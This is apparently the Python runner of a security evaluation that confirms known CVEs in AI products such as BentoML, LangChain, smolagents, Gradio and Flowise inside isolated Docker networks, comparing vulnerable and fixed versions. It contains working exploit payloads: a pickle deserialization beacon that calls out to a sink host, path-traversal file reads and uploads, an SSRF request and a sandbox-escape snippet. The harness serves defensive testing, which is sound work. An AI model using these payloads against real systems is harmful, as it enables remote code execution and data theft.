"""Held-out evaluation runner: differential verification (Step 1) and full 3-round collection (Step 2).

Runs each unseen external AI product inside an isolated internal Docker bridge network.
Each isolated run: dedicated docker bridge (--internal) + tcpdump on the bridge + sink:9999
+ product service container + "integration" client container; frozen PEP 578 hook mounted
into python products' site-packages.

Usage:
  python3 runner.py verify [--only sid1,sid2]
  python3 runner.py full    [--only sid1,sid2]
"""
import base64
import concurrent.futures as cf
import pickle as _pk
import urllib.request as _uq
import json
import sys
import threading
import time
import traceback
from datetime import datetime, timezone
from pathlib import Path

BASE = Path(__file__).resolve().parents[1]
REPO = BASE.parents[2]
LAB = BASE / "lab"
RUNS = REPO / ".runtime" / "heldout-eval" / "runs"
sys.path.insert(0, str(BASE))
from common import IsolatedRun  # noqa: E402

CANARY_PREFIX = "HELDOUT_CANARY"


def smol_trigger_code():
    return (
        "import functools\n"
        "import warnings\n"
        'escaped = str(list(map(functools.partial(getattr, warnings), ["sys"])))\n'
        "final_answer(escaped)\n"
    )


def PLANS():
    plans = {}


    plans["ho-bentoml-pickle-rce"] = dict(
        product="bentoml", cve="CVE-2025-27520", cwe="CWE-502",
        language_framework="Python/Starlette (BentoML)",
        version_vuln="1.4.2", version_fix="1.4.3",
        image_vuln="heldout/bentoml-vuln", image_fix="heldout/bentoml-fix",
        service_name="bentoml-svc", port=3000, python_hook=True,
        app_files={"bentoml_service.py": "service.py"},
        service_cmd="cd /app && bentoml serve service:Demo --host 0.0.0.0 --port 3000",
        health={"path": "/healthz", "timeout_s": 240},
        benign=[
            {"name": "healthz", "method": "GET", "path": "/healthz"},
            {"name": "echo-benign", "method": "POST", "path": "/echo", "json": {"text": "held-out benign ping"}},
        ],
        trigger_steps=[
            {"name": "pickle-rce-beacon", "method": "POST", "path": "/echo",
             "mode": "pickle_beacon",
             "content_type": "application/vnd.bentoml+pickle"},
        ],
        sink_url_prefix="bentoml-rce",
        sink_min=1,
        vuln_body_markers=[],
        fix_expect_status=[415, 400, 403],
    )

    plans["ho-chainlit-element-fileread"] = dict(
        product="chainlit", cve="CVE-2026-22218", cwe="CWE-22",
        language_framework="Python/FastAPI (Chainlit)",
        version_vuln="2.9.3", version_fix="2.9.4",
        image_vuln="heldout/chainlit-vuln", image_fix="heldout/chainlit-fix",
        service_name="chainlit-svc", port=8000, python_hook=True,
        app_files={"chainlit_app.py": "app.py"},
        service_cmd="chainlit run /app/app.py --host 0.0.0.0 --port 8000 --headless",
        health={"path": "/auth/config", "timeout_s": 240},
        element_read_path="/tmp/canary.txt",
        benign=[
            {"name": "auth-config", "method": "GET", "path": "/auth/config"},
            {"name": "project-settings", "method": "GET", "path": "/project/settings"},
            {"name": "index", "method": "GET", "path": "/"},
        ],
        trigger_steps=[
            {"name": "element-path-file-read", "mode": "chainlit"},
        ],
        vuln_body_markers=["HELDOUT_CANARY"],
        vuln_expect_status=200,
        fix_expect_status=[400, 401, 403, 404, 500],
    )

    plans["ho-langchain-lfs-traversal"] = dict(
        product="langchain", cve="CVE-2024-3571", cwe="CWE-22",
        language_framework="Python (LangChain LocalFileStore)",
        version_vuln="0.0.352", version_fix="0.0.353",
        image_vuln="heldout/langchain-vuln", image_fix="heldout/langchain-fix",
        service_name="langchain-svc", port=8000, python_hook=True,
        app_files={"langchain_wrapper.py": "wrapper.py"},
        service_cmd="python3 /app/wrapper.py",
        health={"path": "/health", "timeout_s": 240},
        benign=[
            {"name": "health", "method": "GET", "path": "/health"},
            {"name": "set-note", "method": "POST", "path": "/set",
             "json": {"key": "note1", "value": "held-out benign meeting notes"}},
            {"name": "get-note", "method": "GET", "path": "/get?key=note1"},
        ],
        trigger_steps=[
            {"name": "lfs-key-traversal", "method": "GET",
             "path": "/get?key=" + "../" * 8 + "tmp/canary.txt"},
        ],
        vuln_body_markers=["HELDOUT_CANARY"],
        vuln_expect_status=200,
        fix_expect_status=[400, 403, 404, 500],
    )

    plans["ho-langchaincomm-requests-ssrf"] = dict(
        product="langchain-community", cve="CVE-2025-2828", cwe="CWE-918",
        language_framework="Python (LangChain-Community RequestsGetTool)",
        version_vuln="0.0.27", version_fix="0.0.28",
        image_vuln="heldout/langchain-ssrf-vuln", image_fix="heldout/langchain-ssrf-fix",
        service_name="langchain-comm-svc", port=8000, python_hook=True,
        app_files={"langchain_ssrf_wrapper.py": "wrapper.py"},
        service_cmd="python3 /app/wrapper.py",
        health={"path": "/health", "timeout_s": 240},
        benign=[
            {"name": "health", "method": "GET", "path": "/health"},
            {"name": "fetch-self", "method": "POST", "path": "/fetch",
             "json": {"url": "http://langchain-comm-svc:8000/health", "allow_dangerous": True}},
        ],
        trigger_steps=[
            {"name": "requests-tool-internal-fetch", "method": "POST", "path": "/fetch",
             "json": {"url": "http://sink:9999/langchain-ssrf-r0"}},
        ],
        sink_url_prefix="langchain-ssrf",
        sink_min=1,
        vuln_body_markers=["HELD_OUT_SINK_MARKER"],
    )

    plans["ho-smolagents-sandbox-escape"] = dict(
        product="smolagents", cve="CVE-2025-5120", cwe="CWE-94",
        language_framework="Python (HuggingFace smolagents LocalPythonExecutor)",
        version_vuln="1.16.1", version_fix="1.17.0",
        image_vuln="heldout/smolagents-vuln", image_fix="heldout/smolagents-fix",
        service_name="smolagents-svc", port=8000, python_hook=True,
        app_files={"smolagents_wrapper.py": "wrapper.py"},
        service_cmd="python3 /app/wrapper.py",
        env={"SANDBOX_AUTHORIZED_IMPORTS": "functools,warnings,queue"},
        health={"path": "/health", "timeout_s": 240},
        benign=[
            {"name": "health", "method": "GET", "path": "/health"},
            {"name": "run-math", "method": "POST", "path": "/run",
             "json": {"code": "import math\nfinal_answer(math.sqrt(144))"}},
            {"name": "run-collections", "method": "POST", "path": "/run",
             "json": {"code": "import collections\nfinal_answer(str(collections.Counter('aab').most_common(1)))"}},
        ],
        trigger_steps=[
            {"name": "indirect-submodule-access", "method": "POST", "path": "/run",
             "json": {"code": smol_trigger_code()}},
        ],
        vuln_body_markers=["module 'sys'"],
        vuln_expect_status=200,
        fix_expect_status=[400, 403, 500],
    )

    plans["ho-gradio-component-lfi"] = dict(
        product="gradio", cve="CVE-2024-1561", cwe="CWE-29",
        language_framework="Python/FastAPI (Gradio)",
        version_vuln="4.12.0", version_fix="4.13.0",
        image_vuln="heldout/gradio412-vuln", image_fix="heldout/gradio413-fix",
        service_name="gradio-svc", port=7860, python_hook=True,
        app_files={"gradio_app.py": "app.py"},
        service_cmd="python3 /app/app.py",
        health={"path": "/", "timeout_s": 240},
        component_read_path="/tmp/canary.txt",
        benign=[
            {"name": "index", "method": "GET", "path": "/"},
            {"name": "config", "method": "GET", "path": "/config"},
            {"name": "info", "method": "GET", "path": "/info", "optional": True},
        ],
        trigger_steps=[
            {"name": "component-server-move-resource", "mode": "gradio_component_server"},
        ],
        vuln_body_markers=["HELDOUT_CANARY"],
        vuln_expect_status=200,
        fix_expect_status=[400, 403, 404, 500],
    )

    plans["ho-flowise-attachment-upload"] = dict(
        product="flowise", cve="CVE-2025-26319", cwe="CWE-22",
        language_framework="Node.js/Express (Flowise)",
        version_vuln="2.2.6", version_fix="2.2.8",
        image_vuln="docker.io/flowiseai/flowise:2.2.6",
        image_fix="docker.io/flowiseai/flowise:2.2.8",
        service_name="flowise-svc", port=3000, python_hook=False,
        service_cmd="npx flowise start",
        env={"PORT": "3000"},
        health={"path": "/api/v1/ping", "timeout_s": 240},
        benign=[
            {"name": "ping", "method": "GET", "path": "/api/v1/ping"},
            {"name": "index", "method": "GET", "path": "/"},
            {"name": "mgmt-authz-probe", "method": "GET", "path": "/api/v1/chatflows", "expect_challenge": True},
        ],
        trigger_steps=[
            {"name": "attachment-traversal-upload", "method": "POST", "path": "/api/v1/attachments/ho-cf/ho-chat",
             "multipart": {
                 "fields": [
                     {"name": "chatflowId", "value": ""},
                     {"name": "location", "value": "/tmp"},
                     {"name": "uploads", "value": "[]"},
                 ],
                 "file": {"name": "files", "filename": "../HELDOUT_CANARY_flowise.txt",
                          "content": CANARY_PREFIX + "_FLOWISE_UPLOAD", "type": "text/plain"},
             }},
        ],
        vuln_body_markers=["HELDOUT_CANARY"],
        vuln_expect_status=200,
        fix_expect_status=[400, 403, 404, 500],
    )


    return plans


def sh(cmd, check=True, timeout=120):
    import subprocess
    return subprocess.run(cmd, capture_output=True, text=True, check=check, timeout=timeout)


def now_iso():
    return datetime.now(timezone.utc).isoformat()


def run_one(scenario_id, channel, round_idx, plan):
    image = plan["image_vuln"] if channel == "vuln" else plan["image_fix"]
    sink_url = None
    if plan.get("sink_url_prefix"):
        sink_url = f"http://sink:9999/{plan['sink_url_prefix']}-{channel}-r{round_idx}"
    run = IsolatedRun(scenario_id, channel, round_idx)
    svc_cname = f"{run.net_name}-svc"
    cli_cname = f"{run.net_name}-cli"
    run_dir = run.run_dir
    result = {"scenario_id": scenario_id, "channel": channel, "round": round_idx}
    try:
        run.start_network_and_capture()
        run.start_sink()
        sink_ip = run.container_ip(f"{run.net_name}-sink")

        # ---- product service container ----
        run_cmd = [
            "docker", "run", "-d", "--rm", "--name", svc_cname,
            "--network", run.net_name, "--network-alias", plan["service_name"],
            "--entrypoint", "sh",
        ]
        if plan.get("python_hook"):
            run_cmd += run.hook_mounts(plan["service_name"], py_ver=plan.get("py_ver", "3.12"))
        for src, dst in (plan.get("app_files") or {}).items():
            run_cmd += ["-v", f"{LAB / 'apps' / src}:/app/{dst}:ro"]
        for k, v in (plan.get("env") or {}).items():
            run_cmd += ["-e", f"{k}={v}"]
        run_cmd += [
            "-v", f"{run_dir}:/oa_out",
            image, "-c",
            f"echo {CANARY_PREFIX}_{scenario_id}_{channel}_r{round_idx} > /tmp/canary.txt; {plan['service_cmd']}",
        ]
        sh(run_cmd)
        run.containers.append(svc_cname)
        svc_ip = run.container_ip(svc_cname)

        # ---- extra services (e.g. backing DB), started before the client ----
        for i, extra in enumerate(plan.get("extra_services") or []):
            cname = f"{run.net_name}-x{i}"
            cmd = ["docker", "run", "-d", "--rm", "--name", cname,
                   "--network", run.net_name, "--network-alias", extra["name"]]
            for k, v in (extra.get("env") or {}).items():
                cmd += ["-e", f"{k}={v}"]
            if extra.get("cmd"):
                cmd += ["--entrypoint", "sh", extra["image"], "-c", extra["cmd"]]
            else:
                cmd += [extra["image"]]
            sh(cmd)
            run.containers.append(cname)
            if extra.get("ready_exec"):
                deadline = time.time() + 90
                while time.time() < deadline:
                    res = sh(["docker", "exec", cname] + extra["ready_exec"], check=False)
                    if res.returncode == 0:
                        break
                    time.sleep(3)

        # ---- integration client container ----
        sh([
            "docker", "run", "-d", "--rm", "--name", cli_cname,
            "--network", run.net_name, "--network-alias", "integration",
            "--entrypoint", "sh",
            "-v", f"{LAB / 'client.py'}:/client/client.py:ro",
            "-v", f"{run_dir}:/oa_out",
            "heldout/client", "-c", "sleep 100000",
        ])
        run.containers.append(cli_cname)
        cli_ip = run.container_ip(cli_cname)

        captured = {}

        def subst(o):
            s = json.dumps(o)
            for k, v in captured.items():
                s = s.replace("{" + k + "}", str(v))
            return json.loads(s)

        def write_plan(tsteps=None):
            p = {
                "base_url": f"http://{plan['service_name']}:{plan['port']}",
                "health": plan["health"],
                "benign": subst(plan["benign"]),
                "element_read_path": plan.get("element_read_path"),
            }
            if plan.get("bootstrap_steps") is not None:
                p["bootstrap_steps"] = subst(plan["bootstrap_steps"])
            if tsteps is not None:
                p["trigger_steps"] = tsteps
            (run_dir / "plan.json").write_text(json.dumps(p))

        # ---- health wait ----
        exec_log = run_dir / "client-exec.log"

        def exec_cli(phase, outfile):
            res = sh(["docker", "exec", cli_cname, "python3", "/client/client.py", phase,
                      "/oa_out/plan.json", f"/oa_out/{outfile}"], check=False)
            with open(exec_log, "a") as lf:
                lf.write(f"### {phase} rc={res.returncode}\n{res.stdout}\n{res.stderr}\n")
            return res

        write_plan()
        deadline = time.time() + plan["health"]["timeout_s"]
        healthy = False
        while time.time() < deadline:
            exec_cli("health", "health.json")
            try:
                h = json.loads((run_dir / "health.json").read_text())
            except Exception:
                h = {}
            if h.get("ok"):
                healthy = True
                break
            time.sleep(4)
        if not healthy:
            try:
                res = sh(["docker", "logs", "--tail", "120", svc_cname], check=False)
                (run_dir / "service.log").write_text((res.stdout or "") + (res.stderr or ""))
            except Exception:
                pass
            result["outcome"] = "error"
            result["outcome_detail"] = f"service never became healthy ({plan['health']['path']})"
            return result

        # ---- bootstrap (optional; e.g. create non-admin principal) ----
        if plan.get("bootstrap_steps"):
            exec_cli("bootstrap", "bootstrap.json")
            try:
                captured = json.loads((run_dir / "bootstrap.json").read_text()).get("_captured", {}) or {}
            except Exception:
                captured = {}

        # ---- benign warmup (before trigger window) ----
        write_plan()
        exec_cli("benign", "benign.json")
        benign = json.loads((run_dir / "benign.json").read_text())
        benign_recs = benign.get("benign", [])
        n_benign = sum(1 for x in benign_recs if x.get("status") is not None)
        benign_ok = bool(benign.get("ok"))

        # ---- trigger window ----
        run.mark_trigger_start()
        tsteps = subst(plan["trigger_steps"])
        for i, st in enumerate(tsteps):
            if st.get("mode") == "pickle_beacon":
                class _Beacon:
                    def __reduce__(self):
                        return (_uq.urlopen, (sink_url,))
                st["body_b64"] = base64.b64encode(_pk.dumps(_Beacon())).decode()
                st["content_type"] = "application/vnd.bentoml+pickle"
            if st.get("mode") == "gradio_queue":
                st["data"] = [{"path": sink_url, "url": sink_url, "orig_name": "ho-probe.txt",
                               "meta": {"_type": "gradio.FileData"}}]
            if "json" in st and isinstance(st["json"].get("code"), str) and "-r0" in st["json"]["code"]:
                st["json"]["code"] = st["json"]["code"].replace("-r0", f"-{channel}-r{round_idx}")
            tsteps[i] = st
        write_plan(tsteps)
        exec_cli("trigger", "trigger.json")
        trig = json.loads((run_dir / "trigger.json").read_text())
        trigger_recs = trig.get("trigger", [])
        run.mark_trigger_end()
        time.sleep(1.0)

        # ---- capture service logs ----
        try:
            res = sh(["docker", "logs", "--tail", "300", svc_cname], check=False)
            (run_dir / "service.log").write_text((res.stdout or "") + (res.stderr or ""))
        except Exception:
            pass

        # ---- differential evidence ----
        sink_path = run_dir / "sink_hits.jsonl"
        sink_recs = [json.loads(ln) for ln in sink_path.read_text().splitlines() if ln.strip()]
        expected_sink = f"{plan['sink_url_prefix']}-{channel}-r{round_idx}" if plan.get("sink_url_prefix") else None
        marker_hits = [r for r in sink_recs if expected_sink and expected_sink in json.dumps(r)]
        bodies = " ".join(json.dumps(x) for x in trigger_recs)
        statuses = [x.get("status") for x in trigger_recs]
        has_canary = bool(plan["vuln_body_markers"]) and any(m in bodies for m in plan["vuln_body_markers"])
        sink_ok = bool(marker_hits) and len(marker_hits) >= plan.get("sink_min", 1)
        status_ok = (plan.get("vuln_expect_status") in statuses) if plan.get("vuln_expect_status") else True

        result.update({
            "benign_requests": n_benign, "benign_ok": benign_ok,
            "trigger_statuses": statuses,
            "sink_hits_total": len(sink_recs), "sink_hits_marker": len(marker_hits),
            "trigger_body_has_canary": has_canary,
            "healthy": healthy,
            "roles": {"sink": sink_ip, plan["service_name"]: svc_ip, "integration": cli_ip},
        })
        if channel == "vuln":
            ok = (sink_ok or has_canary) and status_ok
            result["outcome"] = "exploited" if ok else "not_exploited"
            result["outcome_detail"] = (f"statuses={statuses} sink_marker_hits={len(marker_hits)} "
                                        f"canary_in_body={has_canary}")
        else:
            rejected = any(s in (plan.get("fix_expect_status") or []) for s in statuses)
            blocked = not (marker_hits or has_canary)
            result["outcome"] = "blocked" if blocked else "not_blocked"
            result["outcome_detail"] = (f"statuses={statuses} sink_marker_hits={len(marker_hits)} "
                                        f"canary_in_body={has_canary} rejected={rejected}")
        return result
    except Exception as exc:
        result["outcome"] = "error"
        result["outcome_detail"] = f"{type(exc).__name__}: {exc}"
        result["traceback"] = traceback.format_exc()[-1500:]
        return result
    finally:
        try:
            meta_extra = {
                "product": plan["product"], "cve": plan["cve"], "cwe": plan["cwe"],
                "language_framework": plan["language_framework"],
                "version_vuln": plan["version_vuln"], "version_fix": plan["version_fix"],
                "service_name": plan["service_name"], "client_name": "integration",
                "policy_spec": {"egress": {plan["service_name"]: []}, "admin_sources": {},
                                 "authn_declared": [plan["service_name"]] if plan.get("authn_declared") else []},
                "image": image,
                "benign_requests": result.get("benign_requests"),
                "benign_ok": result.get("benign_ok"),
                "differential_verified": None,
                "outcome": result.get("outcome"),
                "outcome_detail": result.get("outcome_detail"),
                "roles": result.get("roles"),
                "trigger_statuses": result.get("trigger_statuses"),
                "sink_hits_marker": result.get("sink_hits_marker"),
                "trigger_body_has_canary": result.get("trigger_body_has_canary"),
                "healthy": result.get("healthy"),
            }
            run.finish(meta_extra)
        except Exception:
            pass


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "verify"
    only = set(filter(None, sys.argv[sys.argv.index("--only") + 1].split(","))) if "--only" in sys.argv else set()
    plans = PLANS()
    if only:
        plans = {k: v for k, v in plans.items() if k in only}
    rounds = [1] if mode == "verify" else [1, 2, 3]
    jobs = [(sid, ch, r, plans[sid]) for sid in plans for ch in ("vuln", "fix") for r in rounds]
    print(f"{mode}: {len(jobs)} runs over {len(plans)} scenarios: {sorted(plans)}", flush=True)
    results_path = RUNS / f"runner-{mode}-results.jsonl"
    lock = threading.Lock()
    with cf.ThreadPoolExecutor(max_workers=12) as ex:
        futs = [ex.submit(run_one, sid, ch, r, p) for sid, ch, r, p in jobs]
        for f in cf.as_completed(futs):
            res = f.result()
            with lock:
                with open(results_path, "a") as fh:
                    fh.write(json.dumps(res) + "\n")
                print(f"[{res['scenario_id']} {res['channel']} r{res['round']}] {res.get('outcome')}: "
                      f"{str(res.get('outcome_detail'))[:150]}", flush=True)
    print("ALL DONE", flush=True)


if __name__ == "__main__":
    main()
